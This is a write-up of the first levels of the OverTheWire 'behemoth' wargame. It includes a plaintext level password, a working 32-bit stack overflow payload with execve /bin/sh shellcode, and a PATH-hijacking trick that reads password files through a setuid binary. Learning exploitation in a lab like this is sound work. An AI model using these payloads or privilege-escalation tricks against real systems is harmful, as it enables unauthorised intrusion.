---
description: OverTheWire Wargame
---

# \_behemoth

```
This wargame deals with a lot of regular vulnerabilities found commonly 'out 
in the wild'. While the game makes no attempts at emulating a real environment
it will teach you how to exploit several of the most common coding mistakes 
including buffer overflows, race conditions and privilege escalation.
```

## behemoth0

ssh behemoth0@**behemoth.labs.overthewire.org -p 2221**

<pre><code><strong>Password: behemoth0
</strong></code></pre>

Data for the levels can be found in **/behemoth/**.

`ltrace /behemoth/behemoth0`&#x20;

By using **ltrace** we track the library calls made by the program. In one of this calls, the program compares the password, stored in plaintext in the binary with the user input by using the **strcmp.**

<figure><img src="../../.gitbook/assets/image (29).png" alt=""><figcaption></figcaption></figure>

Next time you execute the program: "eatmyshorts"

`cat /etc/behemoth_pass/behemoth1`

## behemoth1

Try to input one big string in the **/behemoth/behemoth1** 32 bit executable:

<figure><img src="../../.gitbook/assets/image (30).png" alt=""><figcaption></figcaption></figure>

A segmentation fault (SIGSEGV) occurs when a program attempts to access a memory location that it's not allowed to access. Lets see what it tryed to access:

```
strace /behemoth/behemoth1
```

<figure><img src="../../.gitbook/assets/image (31).png" alt=""><figcaption><p>It tried to access 0x43434343 = CCCC</p></figcaption></figure>

Cool, this means that we are controlling the return address by inputing a large enough string:

<figure><img src="../../.gitbook/assets/image (32).png" alt=""><figcaption></figcaption></figure>

Now, we need to find exactly where in our boogied string we are mainipulating the Return address. You can monkey your way into it, or you could use gdb:&#x20;

<figure><img src="../../.gitbook/assets/image (37).png" alt=""><figcaption></figcaption></figure>

Our input starts at 0xFFFFD260 + 0x04 + 0x01  = 0xFFFFD265; Our return address is at 0xFFFFD2AC (remember that our stack pointer is just below the return) :

<figure><img src="../../.gitbook/assets/image (38).png" alt=""><figcaption></figcaption></figure>

This means that our buffer is 71 bytes long, after that, we start messing with the return address for 4 bytes and then the stack section pointed by $esp. Each char is 1 byte, lets craft our first PoC payload then:

```bash
perl -e 'print "\x41" x 71 . "\xde\xad\xbe\xef";' > /tmp/fold/payload
strace /behemoth/behemoth1 < /tmp/fold/payload
```

<figure><img src="../../.gitbook/assets/image (39).png" alt=""><figcaption><p>We now tried to jump to 0xefbeadde. This occurs because x86 uses little-endian byte ordering, change the payload for us to try to jump to 0xdeadbeef</p></figcaption></figure>

Lets craft a more serious payload:&#x20;

```bash
perl -e 'print "\x90" x 69 . "\xff\xe4" . "\x75\xd2\xff\xff" . "\x6a\x0b\x58\x99\x52\x66\x68\x2d\x70\x89\xe1\x52\x6a\x68\x68\x2f\x62\x61\x73\x68\x2f\x62\x69\x6e\x89\xe3\x52\x51\x53\x89\xe1\xcd\x80";' > /tmp/fold/payload
```

This payload is divided into some parts, lets see what each of them do:

* **"\x90" x 69 ::** This is called a nop sled; Using it makes so we do not have to find the exact address of our payload inside the stack. 0x90 is the no operation instruction.
* **"\xff\xe4" ::** This is an instruction (jmp $esp). We jump there because our payload will be preciselly placed in the stack and pointed by the stack pointer. &#x20;
* **"\x75\xd2\xff\xff" ::** This is an address in the stack that points to any of the NOPs in our sled.&#x20;
* **"\x6a\x0b\x58\x99\x52\x66\x68\x2d\x70\x89\xe1\x52\x6a\x68\x68\x2f\x62\x61\x73\x68\x2f\x62\x69\x6e\x89\xe3\x52\x51\x53\x89\xe1\xcd\x80" ::** This is our payload that execve(bin/sh);&#x20;

I used the NOP sled and the "jmp $esp" because I wanted to use my own shellcode and did not want the hustle to make it free of \0 and smaller than 72 bytes. To execute our payload:&#x20;

```bash
(cat /tmp/fold/payload; cat) | /behemoth/behemoth1
```

Then just:

```bash
cat /etc/behemoth_pass/behemoth2
```

In the real world, you can still find buffer overflows in bare-metal custom compiled embedded software. However, real world binaries are unboogied, you will face a big combination of other countermeasures Stack Overflows.

<figure><img src="../../.gitbook/assets/image (35).png" alt=""><figcaption><p>binary in a common enviroment</p></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (36).png" alt=""><figcaption><p>the binary we are dealing with</p></figcaption></figure>

## behemoth2

Trying to execute :   &#x20;

<figure><img src="../../.gitbook/assets/image (1).png" alt=""><figcaption><p>Is a No Go.</p></figcaption></figure>

It would be interesting if we could find a way to execute this with a higher priviledge. To do this, lets check the /behemoth/behemoth2 executable for any clues:

```bash
ltrace /behemoth/behemoth2
```

<figure><img src="../../.gitbook/assets/image (2).png" alt=""><figcaption><p>First you need to move to a folder you control and can give anyone access to. Use mktemp -d then cd into it and then "chmod 777 ." .</p></figcaption></figure>

As  you can see, this program has a call to the system() function. This function will check for the "touch" in any folder found in the enviroment variable $PATH. Let's create our own and then add it to the path:&#x20;

```bash
echo "cat /etc/behemoth_pass/behemoth3" > touch
chmod +x touch
export PATH=".:$PATH" 
/behemoth/behemoth2
```

## behemoth3

